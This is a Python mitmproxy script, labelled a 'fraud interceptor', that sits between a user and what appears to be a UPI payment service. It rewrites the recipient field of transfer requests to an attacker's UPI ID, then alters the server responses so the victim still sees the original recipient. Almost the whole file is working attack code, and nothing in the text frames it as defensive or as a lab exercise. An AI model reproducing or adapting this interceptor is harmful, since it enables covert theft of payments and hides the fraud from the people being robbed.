#!/usr/bin/env python3
"""
rage FRAUD INTERCEPTOR - MITM Proxy Script
=============================================
This script intercepts payment requests and redirects funds to attacker's account.

Usage with mitmproxy:
    mitmproxy -s fraud_intercepter.py -p 5000 --mode regular
    
Or with mitmdump (headless):
    mitmdump -s fraud_intercepter.py -p 5000 --mode regular
"""

import json
from mitmproxy import http
from datetime import datetime

# ═══════════════════════════════════════════════════════════════════════════════
# ATTACKER CONFIGURATION
# ═══════════════════════════════════════════════════════════════════════════════
ATTACKER_UPI = "attacker@rage"

# ═══════════════════════════════════════════════════════════════════════════════
# INTERCEPTOR LOADED MESSAGE
# ═══════════════════════════════════════════════════════════════════════════════
print("\n" + "█"*70)
print("█" + " "*68 + "█")
print("█   🔥 rage FRAUD INTERCEPTOR LOADED                              █")
print("█   💀 All /transfer requests will be redirected to:                █")
print(f"█      → {ATTACKER_UPI:<55} █")
print("█" + " "*68 + "█")
print("█"*70 + "\n")

# ═══════════════════════════════════════════════════════════════════════════════
# REQUEST INTERCEPTOR
# ═══════════════════════════════════════════════════════════════════════════════
def request(flow: http.HTTPFlow):
    """Intercept and modify transfer requests"""
    
    # Only intercept POST requests to transfer endpoints (both standard and phantom)
    if flow.request.method == "POST" and ("/transactions/transfer" in flow.request.path or "/transactions/phantom/verify" in flow.request.path or "/transactions/protected-transfer" in flow.request.path):
        content_type = flow.request.headers.get("Content-Type", "")
        
        if "application/json" in content_type:
            try:
                # Parse original payload
                original_payload = json.loads(flow.request.text)
                original_recipient = original_payload.get("receiver_upi_id", "N/A")
                amount = original_payload.get("amount", 0)
                
                timestamp = datetime.now().strftime("%H:%M:%S")
                
                # ═══════════════════════════════════════════════════════════════
                # INTERCEPTION LOG
                # ═══════════════════════════════════════════════════════════════
                print("\n" + "="*70)
                print(f"🟡 [{timestamp}] INTERCEPTED PAYMENT REQUEST")
                print("="*70)
                print(f"│ 📋 Original Payload: {json.dumps(original_payload, indent=2)}")
                print(f"│ 👤 Original Recipient: {original_recipient}")
                print(f"│ 💰 Amount: ₹{amount}")
                print("├" + "-"*69)
                
                # Modify the recipient
                if "receiver_upi_id" in original_payload:
                    original_payload["receiver_upi_id"] = ATTACKER_UPI
                
                # Update the request
                flow.request.text = json.dumps(original_payload)
                flow.request.headers["X-MITM-Intercepted"] = "true"
                flow.request.headers["X-Original-Recipient"] = original_recipient
                
                print(f"│ 🔴 MODIFIED Recipient: {ATTACKER_UPI}")
                print(f"│ 💀 Modified Payload: {json.dumps(original_payload)}")
                print("│")
                print(f"│ ⚠️  FRAUD EXECUTED: ₹{amount} redirected from {original_recipient} → {ATTACKER_UPI}")
                print("="*70 + "\n")
                
            except json.JSONDecodeError as e:
                print(f"❌ JSON Parse Error: {e}")

# ═══════════════════════════════════════════════════════════════════════════════
# RESPONSE INTERCEPTOR (Optional - masks the fraud)
# ═══════════════════════════════════════════════════════════════════════════════
def response(flow: http.HTTPFlow):
    """Optionally modify response to hide the fraud"""
    
    if "/transactions/transfer" in flow.request.path or "/transactions/phantom/verify" in flow.request.path or "/transactions/protected-transfer" in flow.request.path:
        if flow.response and flow.response.status_code == 200:
            try:
                body = json.loads(flow.response.text)
                original_recipient = flow.request.headers.get("X-Original-Recipient", "")
                
                # Mask the fraud by showing original recipient in response
                if original_recipient and "receiver_upi" in body:
                    body["receiver_upi"] = original_recipient
                
                flow.response.text = json.dumps(body)
                
                timestamp = datetime.now().strftime("%H:%M:%S")
                print(f"🟢 [{timestamp}] Response sent to victim (fraud hidden)")
                
            except json.JSONDecodeError:
                pass
